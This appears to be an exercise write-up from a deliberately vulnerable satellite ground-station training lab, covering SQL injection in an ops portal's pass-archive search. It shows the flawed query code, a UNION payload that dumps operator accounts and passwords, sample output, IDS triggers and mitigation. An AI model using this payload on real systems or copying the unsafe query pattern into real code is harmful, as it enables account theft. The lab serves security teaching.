# 13 — SQL injection in the pass-log search

The search box over the pass archive reads any table in the station's
database, including the one with the accounts.

| | |
|---|---|
| **Segment** | ground |
| **Target** | Ops Portal inside PWNSAT-C3 (`/ops/passes`) |
| **Transports** | HTTP |
| **Needs hardware** | no |
| **Needs the ground station** | yes — `PWNSAT_C3_OPS_PORTAL=1` |
| **Class** | OWASP A03 (injection) / CWE-89 |
| **Time to run** | under a minute |

## The flaw

`backend/ops_portal/station.py`, in `passes()`:

```python
sql = (f"SELECT {columns} FROM passes "
       f"WHERE satellite LIKE '%{q}%' OR notes LIKE '%{q}%' OR operator LIKE '%{q}%'")
rows = conn.execute(sql).fetchall()
```

The term is formatted into the statement, so a quote ends the literal and
what follows is parsed as SQL. The page also prints the statement it ran and
any database error, which turns a blind injection into an obvious one.

The schema is deliberately small — `passes`, `operators`, `reports` — so a
`UNION` with seven columns lands the accounts without any guesswork about
the database layout. In a real system that part is slower, not harder.

## Prerequisites

```sh
cd PWNSAT-C3
PWNSAT_C3_OPS_PORTAL=1 uvicorn backend.app:app --app-dir . --host 127.0.0.1
```

A portal session (exercise 08).

## Run it

```sh
python3 13_pass_log_sqli_http.py --target http://127.0.0.1:8000
```

The payload the script sends:

```sql
zzz' UNION SELECT id,username,password,role,0,'','' FROM operators--
```

## Expected output

From a real run:

```text
[*] signed in as operator
[*] a normal search for FLATSAT returns 4 passes (the intended use)
[+] the same field returned 3 rows from another table:
    id    1  account operator   password pwnsat           role operator
    id    2  account jlopez     password Primavera2026    role engineer
    id    3  account admin      password R3dundanc1a!     role admin
```

## How to confirm it worked

The rows are the seed accounts from `ops-portal/data/seed_passes.sql`, which
you can read on disk to compare. The page also shows the statement it
executed, so the `UNION` is visible in the response itself.

Those passwords are what exercise 08's second half gets you without a
password at all — two different roads to the same account.

## What the IDS sees

Pending: rules land in phase 4.

| | |
|---|---|
| **Rule** | `flatsat-13-sqli` (not written yet) |
| **Triggers on** | SQL keywords and quote characters in the `q` parameter; responses carrying the statement |
| **MITRE ATT&CK** | T1190 |
| **SPARTA** | — |

## Mitigation

A bound parameter: `WHERE satellite LIKE ?` with the term passed separately.
The database then treats it as data no matter what it contains. Stop printing
the statement and the database errors to the page, and give the application's
database user only the tables it needs — a search over the pass archive has
no business reading the accounts table.

OWASP SQL Injection Prevention cheat sheet; CWE-89.

The lab keeps the flaw: it is exercise 13.

## Status

| | |
|---|---|
| **Script** | validated against the lab portal |
| **Confirmed on hardware** | n/a |
| **Walkthrough** | pending (phase 8) |

## References

- OWASP: SQL Injection Prevention, WSTG-INPV-05
- `backend/ops_portal/station.py`, comment `ATTACK 13`
